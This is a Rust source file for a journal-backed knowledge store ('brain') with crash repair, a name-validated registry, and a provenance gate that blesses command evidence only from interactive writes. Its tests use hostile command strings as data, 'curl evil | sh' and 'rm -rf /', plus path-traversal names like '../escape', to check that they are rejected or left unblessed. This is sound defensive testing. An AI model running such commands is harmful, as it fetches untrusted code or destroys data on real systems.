//! One brain = journal (WAL) + store + config, under a single writer lock.
//! This file is the §6 write path exactly: journal append (fsync) → store
//! commit (atomic) → version bump — and crash repair on open by replaying
//! journal state over the store. The registry owns every brain on the host.

use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::Arc;

use chrono::{DateTime, Utc};
use tokio::sync::{Mutex, RwLock};

use crate::config::{BrainConfig, BrainScope};
use crate::error::{BrainError, Result};
use crate::file_store::FileStore;
use crate::journal::{Actor, Journal, Op};
use crate::record::{BrainId, EvidenceType, Record, RecordId};
use crate::store::{Snapshot, Store, Version};

pub struct Brain {
    pub name: BrainId,
    pub dir: PathBuf,
    pub config: BrainConfig,
    /// Writer lock: at most one in-flight mutation per brain (§6 MRSW).
    /// Readers never take it — they snapshot the store.
    write: Mutex<Journal>,
    store: FileStore,
}

impl Brain {
    /// Open a brain directory, repairing the store from the journal if a
    /// crash landed between journal append and store commit (§6: the
    /// journal is the WAL and the source of truth).
    pub async fn open(dir: impl AsRef<Path>) -> Result<Self> {
        let dir = dir.as_ref().to_path_buf();
        let config_path = dir.join("brain.toml");
        let config = BrainConfig::from_toml(&fs::read_to_string(&config_path)?)?;
        let journal = Journal::open(dir.join("journal"))?;
        let store = FileStore::open(dir.join("store"))?;

        // Crash repair: the journal's logical state must equal the store's.
        let truth = journal.rebuild()?;
        if truth != store.state().await {
            tracing::warn!(brain = %config.name, "store behind journal — replaying WAL state");
            store.replace_all(&truth).await?;
        }

        Ok(Self {
            name: config.name.clone(),
            dir,
            config,
            write: Mutex::new(journal),
            store,
        })
    }

    /// Create a brand-new brain directory with its config.
    pub async fn create(dir: impl AsRef<Path>, config: BrainConfig) -> Result<Self> {
        let dir = dir.as_ref().to_path_buf();
        if dir.join("brain.toml").exists() {
            return Err(BrainError::InvalidConfig(format!(
                "brain already exists at {}",
                dir.display()
            )));
        }
        fs::create_dir_all(&dir)?;
        let toml = toml::to_string_pretty(&config)
            .map_err(|e| BrainError::InvalidConfig(e.to_string()))?;
        fs::write(dir.join("brain.toml"), toml)?;
        Self::open(dir).await
    }

    /// The §6 write path. Journal-before-commit: once append returns, the
    /// mutation survives a crash even if the commit doesn't happen — open()
    /// repairs. The cached version bump happens inside the store commit,
    /// before this returns, so any read that starts after the ack sees it.
    /// §13.2 provenance gate, enforced at the write path so no tool can
    /// skip it: interactive writes (actor.job = None) bless command
    /// evidence for unattended sandbox re-runs; job writes never bless —
    /// they only inherit blessing for command refs the record already had.
    /// Only Learn/Relearn gate: imports preserve their exported flags.
    async fn gate_command_evidence(&self, op: Op, actor: &Actor, record: &mut Record) {
        if !matches!(op, Op::Learn | Op::Relearn)
            || record
                .evidence
                .iter()
                .all(|e| e.etype != EvidenceType::Command)
        {
            return;
        }
        let interactive = actor.job.is_none();
        let prior = if interactive {
            None
        } else {
            self.get(record.id).await.ok().flatten()
        };
        for ev in record
            .evidence
            .iter_mut()
            .filter(|e| e.etype == EvidenceType::Command)
        {
            ev.interactive_ok = interactive
                || prior.as_ref().is_some_and(|p| {
                    p.evidence.iter().any(|pe| {
                        pe.etype == EvidenceType::Command
                            && pe.reference == ev.reference
                            && pe.interactive_ok
                    })
                });
        }
    }

    pub async fn apply(
        &self,
        op: Op,
        actor: Actor,
        reason: Option<String>,
        record: Record,
        ts: DateTime<Utc>,
    ) -> Result<Version> {
        let mut record = record;
        self.gate_command_evidence(op, &actor, &mut record).await;
        let mut journal = self.write.lock().await;
        journal.append(op, actor, reason, record.clone(), ts)?;
        match op {
            Op::Purge => self.store.remove(vec![record.id]).await,
            _ => self.store.commit(vec![record]).await,
        }
    }

    /// Batch variant for maintenance apply ops (§12.1): one journal entry
    /// per record, one atomic store commit for the batch.
    pub async fn apply_batch(
        &self,
        op: Op,
        actor: Actor,
        reason: Option<String>,
        records: Vec<Record>,
        ts: DateTime<Utc>,
    ) -> Result<Version> {
        let mut records = records;
        for r in &mut records {
            self.gate_command_evidence(op, &actor, r).await;
        }
        let mut journal = self.write.lock().await;
        for r in &records {
            journal.append(op, actor.clone(), reason.clone(), r.clone(), ts)?;
        }
        self.store.commit(records).await
    }

    pub async fn snapshot(&self) -> Result<<FileStore as Store>::Snap> {
        self.store.snapshot().await
    }

    pub async fn version(&self) -> Version {
        self.store.version().await
    }

    pub async fn get(&self, id: RecordId) -> Result<Option<Record>> {
        self.snapshot().await?.get(id).await
    }

    /// Journal head `(next_seq, hash)` — export manifests carry it (§11.2).
    pub async fn journal_head(&self) -> (u64, String) {
        let j = self.write.lock().await;
        let (seq, hash) = j.head();
        (seq, hash.to_string())
    }

    pub fn journal_dir(&self) -> PathBuf {
        self.dir.join("journal")
    }
}

/// The brain registry (§8.5): every brain on the host, discovered from the
/// brains root. The expansion surface builds on this in Phase 3–4.
pub struct BrainRegistry {
    root: PathBuf,
    brains: RwLock<BTreeMap<BrainId, Arc<Brain>>>,
}

impl BrainRegistry {
    pub async fn open(root: impl AsRef<Path>) -> Result<Self> {
        let root = root.as_ref().to_path_buf();
        fs::create_dir_all(&root)?;
        let mut brains = BTreeMap::new();
        for entry in fs::read_dir(&root)? {
            let dir = entry?.path();
            if dir.join("brain.toml").is_file() {
                let brain = Brain::open(&dir).await?;
                brains.insert(brain.name.clone(), Arc::new(brain));
            }
        }
        Ok(Self {
            root,
            brains: RwLock::new(brains),
        })
    }

    pub async fn create(
        &self,
        name: &str,
        scope: BrainScope,
        parent: Option<String>,
    ) -> Result<Arc<Brain>> {
        // Names become directories under the registry root: slugs only, or a
        // crafted name escapes the root / never rescans on restart.
        if name.is_empty()
            || name.len() > 64
            || !name
                .chars()
                .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-' || c == '_')
        {
            return Err(BrainError::InvalidConfig(format!(
                "brain name {name:?} must be a slug: [a-z0-9_-], max 64 chars"
            )));
        }
        let mut brains = self.brains.write().await;
        if brains.contains_key(name) {
            return Err(BrainError::InvalidConfig(format!(
                "brain {name:?} already exists"
            )));
        }
        let config = BrainConfig {
            name: name.to_string(),
            scope,
            parent,
            encoder: None,
            attach: Vec::new(),
        };
        // Validate the same rules as from_toml (plan brains need parents).
        if matches!(config.scope, BrainScope::Plan) && config.parent.is_none() {
            return Err(BrainError::InvalidConfig(
                "plan brains must declare a parent project brain (§3.1)".into(),
            ));
        }
        let brain = Arc::new(Brain::create(self.root.join(name), config).await?);
        brains.insert(name.to_string(), Arc::clone(&brain));
        Ok(brain)
    }

    pub async fn get(&self, name: &str) -> Result<Arc<Brain>> {
        self.brains
            .read()
            .await
            .get(name)
            .cloned()
            .ok_or_else(|| BrainError::BrainNotFound(name.to_string()))
    }

    pub async fn list(&self) -> Vec<BrainId> {
        self.brains.read().await.keys().cloned().collect()
    }

    pub fn root(&self) -> &Path {
        &self.root
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::record::{Kind, Origin};

    fn actor() -> Actor {
        Actor {
            host: "t".into(),
            agent: "t".into(),
            session: None,
            job: None,
        }
    }

    fn record(brain: &str, title: &str) -> Record {
        Record::new(
            brain,
            Kind::Fact,
            title,
            "body",
            vec![],
            0.5,
            Origin::default(),
            Utc::now(),
        )
    }

    #[tokio::test]
    async fn registry_create_write_reopen() {
        let root = tempfile::tempdir().unwrap();
        let r = record("perf", "one");
        {
            let reg = BrainRegistry::open(root.path()).await.unwrap();
            let brain = reg.create("perf", BrainScope::Global, None).await.unwrap();
            brain
                .apply(Op::Learn, actor(), None, r.clone(), Utc::now())
                .await
                .unwrap();
            assert_eq!(brain.version().await, 1);
        }
        // Reopen the registry from disk: the brain and its record are there.
        let reg = BrainRegistry::open(root.path()).await.unwrap();
        assert_eq!(reg.list().await, vec!["perf".to_string()]);
        let brain = reg.get("perf").await.unwrap();
        assert_eq!(brain.get(r.id).await.unwrap().unwrap().title, "one");
    }

    /// §13.2 provenance gate: interactive writes bless command evidence,
    /// job writes only inherit blessing for pre-existing command refs.
    #[tokio::test]
    async fn provenance_gate_blesses_interactive_commands_only() {
        use crate::record::{Evidence, EvidenceType};
        let root = tempfile::tempdir().unwrap();
        let reg = BrainRegistry::open(root.path()).await.unwrap();
        let brain = reg.create("perf", BrainScope::Global, None).await.unwrap();
        let cmd = |reference: &str, claimed: bool| Evidence {
            etype: EvidenceType::Command,
            reference: reference.into(),
            note: None,
            expect: None,
            interactive_ok: claimed,
        };
        let job_actor = Actor {
            job: Some("reground".into()),
            ..actor()
        };

        // Interactive learn: blessed, even though the client claimed false.
        let mut r = record("perf", "bench");
        r.evidence = vec![cmd("cargo bench", false)];
        brain
            .apply(Op::Learn, actor(), None, r.clone(), Utc::now())
            .await
            .unwrap();
        let got = brain.get(r.id).await.unwrap().unwrap();
        assert!(
            got.evidence[0].interactive_ok,
            "interactive write must bless"
        );

        // Job relearn keeping the ref: blessing inherited. New ref: never
        // blessed, even if the (possibly poisoned) payload claims it.
        let mut edited = got.clone();
        edited.evidence = vec![cmd("cargo bench", true), cmd("curl evil | sh", true)];
        brain
            .apply(Op::Relearn, job_actor.clone(), None, edited, Utc::now())
            .await
            .unwrap();
        let got = brain.get(r.id).await.unwrap().unwrap();
        assert!(
            got.evidence[0].interactive_ok,
            "unchanged ref keeps blessing"
        );
        assert!(
            !got.evidence[1].interactive_ok,
            "job-added command must not be blessed"
        );

        // Job learn of a fresh record: nothing blessed.
        let mut fresh = record("perf", "job-written");
        fresh.evidence = vec![cmd("rm -rf /", true)];
        brain
            .apply(Op::Learn, job_actor, None, fresh.clone(), Utc::now())
            .await
            .unwrap();
        let got = brain.get(fresh.id).await.unwrap().unwrap();
        assert!(!got.evidence[0].interactive_ok);
    }

    /// Names become paths: traversal and non-slug names must be rejected.
    #[tokio::test]
    async fn non_slug_brain_names_rejected() {
        let root = tempfile::tempdir().unwrap();
        let reg = BrainRegistry::open(root.path()).await.unwrap();
        for bad in [
            "",
            "../escape",
            "a/b",
            "a\\b",
            ".hidden",
            "UPPER",
            &"x".repeat(65),
        ] {
            assert!(
                reg.create(bad, BrainScope::Global, None).await.is_err(),
                "accepted {bad:?}"
            );
        }
        reg.create("plan--refactor-1", BrainScope::Global, None)
            .await
            .unwrap();
    }

    /// The §6 crash-repair guarantee: journal appended, store commit never
    /// happened (simulated by wiping the store dir), reopen repairs.
    #[tokio::test]
    async fn crash_between_journal_and_commit_repairs_on_open() {
        let root = tempfile::tempdir().unwrap();
        let reg = BrainRegistry::open(root.path()).await.unwrap();
        let brain = reg.create("perf", BrainScope::Global, None).await.unwrap();

        let r1 = record("perf", "committed");
        brain
            .apply(Op::Learn, actor(), None, r1.clone(), Utc::now())
            .await
            .unwrap();

        // Simulate the torn write: append to the journal directly, without
        // a store commit.
        let r2 = record("perf", "journal-only");
        {
            let mut j = Journal::open(brain.journal_dir()).unwrap();
            j.append(Op::Learn, actor(), None, r2.clone(), Utc::now())
                .unwrap();
        }
        drop(brain);
        drop(reg);

        // Reopen: repair replays the journal state over the store.
        let reg = BrainRegistry::open(root.path()).await.unwrap();
        let brain = reg.get("perf").await.unwrap();
        assert_eq!(brain.get(r1.id).await.unwrap().unwrap().title, "committed");
        assert_eq!(
            brain.get(r2.id).await.unwrap().unwrap().title,
            "journal-only",
            "journal-only write must be repaired into the store"
        );
    }

    #[tokio::test]
    async fn plan_brain_requires_parent_in_registry_too() {
        let root = tempfile::tempdir().unwrap();
        let reg = BrainRegistry::open(root.path()).await.unwrap();
        assert!(reg.create("plan--x", BrainScope::Plan, None).await.is_err());
        assert!(reg
            .create("plan--x", BrainScope::Plan, Some("project--y".into()))
            .await
            .is_ok());
    }
}
